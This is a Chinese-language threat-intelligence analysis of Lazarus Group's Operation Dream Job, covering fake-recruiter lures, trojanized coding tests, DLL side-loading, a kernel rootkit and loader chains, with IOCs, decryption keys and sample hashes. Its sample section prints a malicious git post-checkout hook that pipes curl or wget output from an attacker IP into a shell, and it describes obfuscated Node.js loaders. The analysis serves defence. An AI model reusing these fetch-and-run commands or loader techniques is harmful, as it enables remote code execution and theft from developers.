# [APT] Lazarus Operation Dream Job LinkedIn假猎头带毒编程测试攻击

* **攻击类型**：APT 职业社工长期诱骗与供应链投毒（LinkedIn 假猎头长期养熟 + 带毒编程测试 ISO / 恶意 Git Hook / 密码保护压缩包与伪装 PDF 阅读器 `SecurityPDF` + DLL 侧加载 + Windows 内核零日提权 `CVE-2026-68820`）
* **活跃时间与地区**：2019 年 9 月至 2026 年 8 月持续多波次演进（2019-09 至 12 欧洲与中东航空防务；2023-09 披露西班牙航空航天企业遭渗透；2026-01 至 08 欧洲、印度与巴西防务/无人机/机器人企业及全球开发者） · 欧洲（西班牙、法国、德国等）、中东、印度、巴西及北美航空航天、国防军工、科技与加密开发企业 · Check Point 2026 年披露 40 组关联样本 SHA-256 及至少 17 个被控中继节点，ESET 2023 年披露 13 组核心载荷 SHA-1 与 11 个被控合法网站 C2
* **涉事软件与样本**：
  * **攻击组织与行动代号**：朝鲜侦察总局关联 APT 组织 Lazarus Group（又称 HIDDEN COBRA）；行动系列统称 Operation Dream Job（含 Operation In(ter)ception 与开发者分支 Contagious Interview）
  * **冒充企业与社工载体**：LinkedIn 假猎头/HR 账号及高仿企业官网（通过 SEO 排至搜索首位）冒充 Collins Aerospace（原 Rockwell Collins）、General Dynamics、Meta（Facebook/Instagram/WhatsApp）、Lockheed Martin（招聘简章诱饵）及隐私增强技术公司 Enveil；投递加密 RAR/ZIP、OneDrive 链接、带毒编程测试镜像 `Quiz1.iso`（`Quiz1.exe`）/ `Quiz2.iso`（`Quiz2.exe`）、Git Hook 脚本及木马化开源 PDF 阅读器 `SecurityPDF`（基于 MuPDF）
  * **核心载荷与漏洞利用**：`NickelLoader`（`PresentationHost.exe` + 伪造 `NppyPluginDll.dll`/`mscoree.dll`）、`miniBlindingCan`（`colorcpl.exe` + `colorui.dll`）、`LightlessCan` v1.0（`fixmapi.exe` + `mapistub.dll` / `tabcal.exe` + `HID.dll` -> `AppResolver.dll` -> `oci.dll` -> `msdtc.exe` + `LLTMapperAPI.dll` -> `grpedit.dat`）、`MISTPEN`（`libmupdf.dll` 侧加载，基于 Microsoft Graph API + OneDrive）、`FudModule` v3.1（`Afd4Eop12_x64.dll` 利用 Windows `afd.sys` 零日竞态释放后重用漏洞 **CVE-2026-68820**）、`ForestTiger`、`Troy` 后门（64 位 DLL，含 17 条指令）、`RelayShell` PHP Webshell（利用 Roundcube 反序列化漏洞 **CVE-2025-49113** 植入被控服务器）、定制 Dropbox 客户端 `dbxcli`、魔改 `PowerShdll` 及数字签名证书 `16:20 Software, LLC`
  * **C2 与钓鱼域名**：`envell[.]xyz`、`enveil[.]online`、`uxtramine[.]org`（假冒 Enveil `SecurityPDF` 下载站）；IP `135.181.67[.]203`、`135.181.185[.]158`；以及被攻陷的 WordPress/Roundcube/PrestaShop 合法站点（如 `bug.restoroad[.]com`、`hurricanepub[.]com`、`turnscor[.]com` 等）
  * **关联本地样本（SHA-256）**：`a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c`（`malicious_post-checkout.sh`，`Lazarus-GitHook-3OS`）、`a3f413338c28c464f0c2b2369f1bc1b203261fae68c808b73c2df782dc4b1c27`（`stage2_payload.js`，`Lazarus-Stage2-NodeJS`）、`683a1607808f49446191d775d181ec9cccd1d629fba76e4d416fa54d1cf42630`（`stage3_load.js`，`Lazarus-Stage3-NodeJS`）、`45c094b760d91635e58bd5e73baa9ca21ba081f97492dca1e066627fadde2590`（`botchk.js`，`Lazarus-ContagiousInterview-JS`），均归档于 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（LinkedIn 假猎头长期建联与高薪职位抛饵）

* **行为序列与强迫交互**：
  1. Lazarus 操作员在 LinkedIn 注册虚假猎头/HR 账号，冒充 Collins Aerospace、General Dynamics（2019 年案例）、Meta（2023 年西班牙航空航天公司案例）或 Enveil（2026 年案例）等知名军工、航空或科技企业招聘官。在 2026 年部分行动中，攻击者甚至直接利用先前攻陷的法国国防相关机构真实邮箱向全球其他防务目标发送鱼叉邮件以提升公信力。
  2. 攻击者通过 LinkedIn 站内私信主动联系高价值航空航天或软件研发工程师，抛出一份极具吸引力的虚假高薪职位邀约；待目标产生兴趣并回应后，再顺势引导至私人邮箱或云盘链接接收「岗位薪资说明」「技术评估」或「入职编程考核」。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（ESET 2020 / 2023 / Check Point 2026）】**
> * 冒充 Collins Aerospace 与 General Dynamics 人力资源代表的虚假 LinkedIn 账号主动私信欧洲与中东航空航天、军工企业员工，抛出极具吸引力的高薪岗位邀约并顺势引导接收职位文档。
> * 在西班牙航空航天公司案例中，攻击者冒充 Meta 招聘官通过 LinkedIn 私信员工，要求其通过两道编程测试证明自身 C++ 开发熟练度（`"masquerading as a recruiter for Meta... the scammer’s request to prove the victim’s proficiency in the C++ programming language"`）。
> * 在 2026 年 Enveil 变体中，受害者收到冒充隐私增强技术公司 Enveil 的虚假录用通知或职位评估邀请（`"victims receive fraudulent job offers impersonating Enveil, a Privacy Enhancing Technology company"`）。

#### 阶段 2：诱导进入与分阶段下载（SEO 假官网 + 加密压缩包 + 带毒编程测试）

* **行为序列与强迫交互**：
  1. **早期 LNK/RAR 投递链（Operation In(ter)ception）**：通过 LinkedIn 私信或对应假邮箱发送 OneDrive 云盘链接，诱导下载受密码保护的 `.rar` 压缩包（内含 `.lnk` 快捷方式）。
  2. **ISO 编程题投递链（西班牙航空航天案）**：将 `Quiz1.iso` 与 `Quiz2.iso` 上传至第三方云存储平台并把下载链接发给受试员工，要求其在公司设备上下载运行这两个「算法笔试程序」并改写其 C++ 逻辑。
  3. **假 PDF 阅读器分离投递链（2026 年 `SecurityPDF` 案）**：攻击者架设至少 3 个高仿 Enveil 官网的钓鱼域名（如 `envell[.]xyz`、`enveil[.]online`、`uxtramine[.]org`）并利用搜索引擎优化（SEO）使假站稳居 `"Enveil SecurityPDF"` 搜索结果首位，将「发送加密恶意 PDF 职位描述（如冒充 Lockheed Martin 岗位说明）」与「引导受害者去官网下载专用木马阅读器 `SecurityPDF`」拆分为两个独立步骤以规避安全软件关联检测。
  4. **Git 面试仓库投毒链（关联实样）**：面向软件与 Web3 开发者发送「远程面试代码测试仓库」链接，诱使开发者执行 `git clone` / `git checkout` 或运行 `node` 项目脚本。
* **真实诱骗原话 / 界面文案**：

> **【SEO 假官网搜索诱饵与编程题目（Check Point 2026 / ESET 2023）】**
> * 假官网搜索关键词与标题呈现为 `"Enveil SecurityPDF"`（在搜索引擎中位列第一条结果，诱导受害者从看似正规厂商的网站下载木马化 PDF 阅读器）。
> * 编程挑战程序 `Quiz1.exe` 在命令行打印 `"Hello, World!"`，`Quiz2.exe` 则提示用户输入数字并打印以 `1` 和 `2` 开头的斐波那契数列，诱使开发者专注分析代码逻辑并用 C++ 重写。

#### 阶段 3：端内强迫交互与触发（解压打开、运行笔试程序或加载专用 PDF）

* **行为序列与强迫交互**：
  1. **RAR/LNK 场景**：受害者输入密码解压并双击 `.lnk` 文件；前端立即在默认浏览器打开看似正常的岗位薪资 PDF 诱饵分散注意，后台则调用命令提示符创建隐蔽目录、复制重命名 `WMIC.exe` 并建立计划任务周期性拉取执行远程 XSL 脚本。
  2. **编程题 ISO 场景**：员工在公司电脑上挂载 `Quiz1.iso` / `Quiz2.iso` 并运行 `Quiz1.exe` / `Quiz2.exe`，程序在前台输出 `"Hello, World!"` 或斐波那契数列的同时，于后台释放并启动 `C:\ProgramShared\PresentationHost.exe` 侧加载恶意 `mscoree.dll`。
  3. **`SecurityPDF` 场景**：受害者按要求启动木马化阅读器 `SecurityPDF`（可通过 `File → Open` 对话框或拖拽方式打开恶意 PDF），阅读器检索文件内特定标记 `This document is encrypted with sumatrapdf reader!!!!!!!!!!!!`，随即以单字节密钥 `0x39` XOR 解密内嵌载荷并落地运行 `%TEMP%\new.exe`。
  4. **DLL 侧加载 PDF 阅读器场景（2026 年 Chain 1）**：运行加密 ZIP 内的合法签名 PDF 阅读器，触发同目录恶意 `libmupdf.dll` 侧加载；DLL 在前台弹出高仿 Lockheed Martin 职位说明书 PDF 掩人耳目，后台直接在内存中解密执行 `MISTPEN`。
* **真实诱骗原话 / 界面文案**：

> **【PDF 触发内部标记与掩护载体（Check Point 2026）】**
> * 恶意 PDF 文件内嵌触发标识串：`"This document is encrypted with sumatrapdf reader!!!!!!!!!!!!"`
> * 前台弹窗展示冒充 Lockheed Martin 招聘简章或行业岗位薪资明细的诱饵 PDF 文档（`"PDF decoy impersonating Lockheed Martin job description"`）。

#### 阶段 4：驻留、零日内核提权、窃密与 BEC 二次变现

* **行为序列与强迫交互**：
  1. **强环境护栏与无声命令仿真（`LightlessCan`）**：在西班牙航空航天案例中，`NickelLoader`（经 3 个 16 字节关键词 XOR 生成 AES-128 密钥解密）在内存中部署 `miniBlindingCan` 与新一代旗舰后门 `LightlessCan` v1.0。`LightlessCan` 支持 68 个命令槽位（已实现 43 项），直接在二进制内部重新实现 `ipconfig`、`net`、`netsh`、`reg`、`sc`、`tasklist`、`wmic`、`schtasks`、`systeminfo`、`arp` 等系统命令以避免派生嘈杂的控制台子进程；复杂加载链更绑定受害机注册表 BIOS 日期、主板厂商与磁盘标识符（写入 `%WINDOWS%\System32\4F59FB87DF2F`）作为解密密钥，确保载荷仅能在目标主机上解密运行。
  2. **内核零日提权致盲 EDR 与持久化（2026 年 `MISTPEN` + `FudModule` v3.1）**：`MISTPEN` 经 Microsoft Graph API 与 OneDrive 加密通道先后加载 `GetInfoPlugin`、`PvPlugin`、`OneScreenCapture` 完成主机侦察与多屏截图；随后通过共享 RPC 缓冲区（GOST-CBC + Kyber/ML-KEM 密钥协商）拉取 `Afd4Eop12_x64.dll`，利用 Windows `afd.sys` 驱动未公开竞态条件导致的释放后重用零日漏洞 **CVE-2026-68820**（针对 Windows 11 Build 26100/26200）夺取 `SYSTEM` 权限并加载 `FudModule` v3.1 内核 Rootkit——清除 94 组 ETW 提供程序、摘除安全回调与微过滤驱动、并篡改 `VerifiedAndReputablePolicyState` 置零重载智能应用控制（Smart App Control）策略，随后植入 `ForestTiger` 或 17 指令远控后门 `Troy`。
  3. **隐蔽中继与跨手段变现**：C2 通信全面复用暗网购得凭据并经 **CVE-2025-49113** 攻陷的 Roundcube 邮件服务器、WordPress 及 PrestaShop 站点部署的 `RelayShell` PHP 中继（至少 17 台被控主机充当跳板）；早期 `Operation In(ter)ception` 案例则利用定制 `dbxcli` 向 Dropbox 外传机密文件，并在末期直接劫持受害者企业邮箱往来账单线程，伪造近似邮箱催促客户向攻击者银行账户汇款（BEC 商业邮件诈骗），且攻击结束后常注销假 LinkedIn 账号销毁痕迹。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向终端用户的界面诱骗文案（`FudModule` 与 `LightlessCan` 均静默后台执行；BEC 变现阶段则以篡改收款账户的正常商务催款邮件冒充受害企业员工发往客户）。

---

### 真实样本静态逆向与代码对抗特征

* **ESET 西班牙航空航天案核心加载器与执行护栏（ESET 2023 报告）**：
  * **四段式 DLL 侧加载配对表**：
    * `C:\ProgramShared\PresentationHost.exe` -> `mscoree.dll`（木马化 `NppyPluginDll.dll`，导出函数 `CorExitProcess`）-> `NickelLoader`
    * `C:\ProgramData\Adobe\colorcpl.exe` -> `colorui.dll`（VMProtect 加壳 `ShellCodeLoader` + `ShellcodeRDI`，导出 `LaunchColorCpl`，XOR 长密钥 `COLORCPL.EXECOLORUI.DLL669498484488D3F22712CC5BACA6B7A7`）-> `miniBlindingCan`
    * `C:\ProgramData\Oracle\Java\fixmapi.exe` -> `mapistub.dll`（木马化 Lua 插件 1.4，导出 `FixMAPI`，三词 XOR AES-128 密钥：`fixmapi.exe` + `IP7pdINfE9uMz63n` + `AudioEndpointBuilder`）-> `LightlessCan`（简版）
    * `C:\ProgramData\Adobe\ARM\tabcal.exe` -> `HID.dll`（木马化 `MZC8051.dll`，导出 `HidD_GetHidGuid`，读取 `%WINDOWS%\system32\thumbs.db` 中 `LocalServiceNetworkRestricted` 解密 `AppResolver.dll`）-> RC6 256 位密钥 `DA 48 A3 14 8D BF E2 D2 EF 91 12 11 FF 75 59 A3 E1 6E A0 64 B8 78 89 77 A0 37 91 58 5A FF FF 07` 解密释放 `C:\windows\system32\oci.dll`、`C:\windows\system32\grpedit.dat` 与 `%WINDOWS%\System32\wlansvc.cpl` -> `msdtc.exe` 加载 `oci.dll` 解密 `LLTMapperAPI.dll` -> 读取 `%WINDOWS%\System32\4F59FB87DF2F` 硬件绑定指纹解锁 `LightlessCan`
* **Check Point 2026 年 `Troy` 后门、`RelayShell` 与 `FudModule` v3.1 逆向特征**：
  * **`SecurityPDF` 篡改点**：劫持 `File → Open` 与拖放（drag-and-drop）例程，扫描标记 `This document is encrypted with sumatrapdf reader!!!!!!!!!!!!`，以 `0x39` 单字节 XOR 解密释放 `%TEMP%\new.exe` 反射加载 `Troy`。
  * **`Troy` PDB 路径与协议**：PDB 路径 `E:\HK\Tool_Module\Troy_Handle\1Troy_Create_Dll_Tool\x64\Release\Test_Dll.pdb`；使用 JSON 信封 `{ "to":"<channel>", "msg":"<base64>" }` 与 C2 交互，支持 `ZIPDOWNLOAD`（调用 PowerShell `Compress-Archive`）、`CMD`（跟踪 `cd /d` 状态与 10 秒看门狗）、`mem <dllpath> <pid>`（`RtlCreateUserThread` 远程反射注入）等 17 条命令。
  * **`RelayShell` 会话中继机制**：依据 POST 密码区分 `Victim mode` 与 `Operator mode`，通过 `<session_id><object>.log`（`1` 为受害端、`2` 为操作端）在被控服务器临时文件区完成双向指令中继（YARA 特征含替换表 `D9hWnVEqdgzJ67/B8euS0yKCIMrw5jc:fGUX3AakLH2oYQRp`）。
* **关联本地跨平台开发者投毒实样（实盘字节核验）**：
  * **三平台 Git Hook `malicious_post-checkout.sh`（`a129de4f...`，`500` B）**：
    ```sh
    case "$OSTYPE" in
      darwin*)  curl -s hxxp://144[.]172[.]103[.]226/301/301m -L | sh ;;
      linux*)   wget -qO- hxxp://144[.]172[.]103[.]226/301/301l | sh ;;
      msys*|cygwin*) curl -s hxxp://144[.]172[.]103[.]226/301/301w | cmd ;;
    esac
    ```
    （在开发者执行 `git checkout` 时按宿主 `$OSTYPE` 自动无文件管道执行对应 OS 载荷，输出重定向至 `/dev/null`。）
  * **Node.js 二/三阶段异步脱离加载链（`stage2_payload.js` `a3f41333...`，`3,521` B + `stage3_load.js` `683a1607...`，`9,809` B）**：
    * `stage2_payload.js` 采用 `javascript-obfuscator` 字符串数组轮转与 `parseInt` 校验混淆，尾部经 `child_process` 以 `['-e', k]` 传参并 `eval(k)` 配合 `Buffer` 编解码实现纯内存加载。
    * `stage3_load.js` 使用自定义 Base64 字符串池（`zMLUAxnO`、`DcbMywLS` 等），尾部通过 `child_process` 派生子进程并显式携带 `{'detached':!0x0}` 与 `stdio` 选项且静默捕获异常（`catch(D){}`），使恶意进程在开发者关闭终端窗口后继续驻留后台。
  * **Node.js 混淆模块 `botchk.js`（`45c094b7...`，`49,855` B）**：以 `'use strict'` 开头结合 `_0x1515` 字符串数组移位自校验循环，导入 `https`、`http` 与 `fs` 模块并在主入口异常时调用 `process.exit(1)`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Operation In(ter)ception: Aerospace and military companies in the crosshairs of cyberspies - ESET](https://www.welivesecurity.com/2020/06/17/operation-interception-aerospace-military-companies-cyberspies)
  * [Lazarus luring employees with trojanized coding challenges - ESET](https://www.welivesecurity.com/en/eset-research/lazarus-luring-employees-trojanized-coding-challenges-case-spanish-aerospace-company)
  * [Shattering the Dream: When a Job Offer Becomes a Zero-Day Attack - Check Point](https://research.checkpoint.com/2026/shattering-the-dream-when-a-job-offer-becomes-a-zero-day-attack)
* **真实下载样本**：
  * [MalwareBazaar: a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c](https://bazaar.abuse.ch/sample/a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c/) | SHA-256: `a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c` (`malicious_post-checkout.sh`, `Lazarus-GitHook-3OS`) | 本地归档: `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/Lazarus-GitHook-3OS_a129de4fd4f1_a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip` ; `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/Lazarus-GitHook-3OS_a129de4fd4f1374a.sh`
  * [MalwareBazaar: a3f413338c28c464f0c2b2369f1bc1b203261fae68c808b73c2df782dc4b1c27](https://bazaar.abuse.ch/sample/a3f413338c28c464f0c2b2369f1bc1b203261fae68c808b73c2df782dc4b1c27/) | SHA-256: `a3f413338c28c464f0c2b2369f1bc1b203261fae68c808b73c2df782dc4b1c27` (`stage2_payload.js`, `Lazarus-Stage2-NodeJS`) | 本地归档: `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/Lazarus-Stage2-NodeJS_a3f413338c28_a3f413338c28c464f0c2b2369f1bc1b203261fae68c808b73c2df782dc4b1c27.zip` ; `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/Lazarus-Stage2-NodeJS_a3f413338c28c464.js`
  * [MalwareBazaar: 683a1607808f49446191d775d181ec9cccd1d629fba76e4d416fa54d1cf42630](https://bazaar.abuse.ch/sample/683a1607808f49446191d775d181ec9cccd1d629fba76e4d416fa54d1cf42630/) | SHA-256: `683a1607808f49446191d775d181ec9cccd1d629fba76e4d416fa54d1cf42630` (`stage3_load.js`, `Lazarus-Stage3-NodeJS`) | 本地归档: `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/Lazarus-Stage3-NodeJS_683a1607808f_683a1607808f49446191d775d181ec9cccd1d629fba76e4d416fa54d1cf42630.zip` ; `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/Lazarus-Stage3-NodeJS_683a1607808f4944.js`
  * [MalwareBazaar: 45c094b760d91635e58bd5e73baa9ca21ba081f97492dca1e066627fadde2590](https://bazaar.abuse.ch/sample/45c094b760d91635e58bd5e73baa9ca21ba081f97492dca1e066627fadde2590/) | SHA-256: `45c094b760d91635e58bd5e73baa9ca21ba081f97492dca1e066627fadde2590` (`botchk.js`, `Lazarus-ContagiousInterview-JS`) | 本地归档: `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/Lazarus-ContagiousInterview-JS_45c094b760d9_45c094b760d91635e58bd5e73baa9ca21ba081f97492dca1e066627fadde2590.zip` ; `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/Lazarus-ContagiousInterview-JS_45c094b760d91635.js`
